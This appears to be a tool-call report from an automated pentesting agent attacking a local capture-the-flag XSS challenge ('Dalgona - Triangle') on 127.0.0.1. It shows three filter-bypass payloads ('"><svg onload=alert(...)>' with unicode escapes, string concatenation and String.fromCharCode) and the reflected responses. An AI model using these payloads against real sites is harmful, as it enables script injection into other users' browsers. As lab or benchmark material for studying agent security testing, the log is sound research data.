# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrgZrvXNjlW6rxUTTCeN0SGTEw
- **Identifier**: bypass_str_xss_payload

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 2048
max-requests: 100
method: GET
query:
    name: '{{params(p)}}'
redirect-times: 3
runtime_id: a2ac0dfa-fd93-4b61-9f92-79362c331183
timeout: 10
url: http://127.0.0.1:32958/page
variables:
    p:
        - '"><svg onload=alert(''\u0058SS'')>'
        - '"><svg onload=alert(''XS''+''S'')>'
        - '"><svg onload=alert(String.fromCharCode(88,83,83))>'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 932,
      "duration_ms": 200,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32958\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 232,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 08:36:00 GMT\r\nContent-Length: 932\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003csvg onload=alert('\\u0058SS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-2915530946.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 08:36:00 GMT\r\nContent-Length: 932\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003csvg onload=alert('\\u0058SS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1087,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 930,
      "duration_ms": 194,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32958\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 234,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 08:36:00 GMT\r\nContent-Length: 930\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003csvg onload=alert('XS'+'S')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1493847193.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 08:36:00 GMT\r\nContent-Length: 930\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003csvg onload=alert('XS'+'S')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1085,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 951,
      "duration_ms": 199,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32958\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 253,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 08:36:01 GMT\r\nContent-Length: 951\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003csvg onload=alert(String.fromCharCode(88,83,83))\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-467871205.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 08:36:01 GMT\r\nContent-Length: 951\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss15.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003csvg onload=alert(String.fromCharCode(88,83,83))\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1106,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-results-3087223294.txt",
  "request_completed_count": 3,
  "request_count": 3,
  "request_sent_count": 3,
  "response_received_count": 3,
  "status_code_distribution": {
    "200": 3
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 3 requests, concurrent=1 ===
[info] [1/3] http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E -> status=200, body=932 bytes, duration=200ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/3] http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E -> status=200, body=930 bytes, duration=194ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/3] http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E -> status=200, body=951 bytes, duration=199ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-results-3087223294.txt
[info] === Batch Request Summary ===
Total: 3, Sent: 3, Responses: 3, Filtered: 0, Transport errors: 0
Status distribution: map[200:3]

--- Request #1 ---
URL: http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E
Path: /page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E
HTTPS: false
Status: 200
Size: 932 bytes
Duration: 200ms
request #1 packet (preview):
GET /page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-2915530946.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:36:00 GMT
Content-Length: 932


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg onload=alert('\u0058SS')>">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
URL: http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E
Path: /page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E
HTTPS: false
Status: 200
Size: 930 bytes
Duration: 194ms
request #2 packet (preview):
GET /page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1493847193.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:36:00 GMT
Content-Length: 930


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg onload=alert('XS'+'S')>">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
URL: http://127.0.0.1:32958/page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E
Path: /page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E
HTTPS: false
Status: 200
Size: 951 bytes
Duration: 199ms
request #3 packet (preview):
GET /page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E HTTP/1.1
Host: 127.0.0.1:32958
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-467871205.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:36:01 GMT
Content-Length: 951


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg onload=alert(String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=%22%3E%3Csvg+onload%3Dalert%28%27%5Cu0058SS%27%29%3E | 200 | 932 | 200ms | 
2 | /page?name=%22%3E%3Csvg+onload%3Dalert%28%27XS%27%2B%27S%27%29%3E | 200 | 930 | 194ms | 
3 | /page?name=%22%3E%3Csvg+onload%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E | 200 | 951 | 199ms | 

[info] multi-packet summary: requests=3, sent=3, responses=3, filtered=0, errors=0, status=map[200:3]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/12_do_http_request_bypass_str_xss_payload/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/12_do_http_request_bypass_str_xss_payload/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/12_do_http_request_bypass_str_xss_payload/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/12_do_http_request_bypass_str_xss_payload/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/12_do_http_request_bypass_str_xss_payload/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/12_do_http_request_bypass_str_xss_payload/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/9_session_20261201_a2ac0/task_react-http12700132958the_main_goal_i-3MrgJ1VU/tool_calls/12_do_http_request_bypass_str_xss_payload/manifest.json)
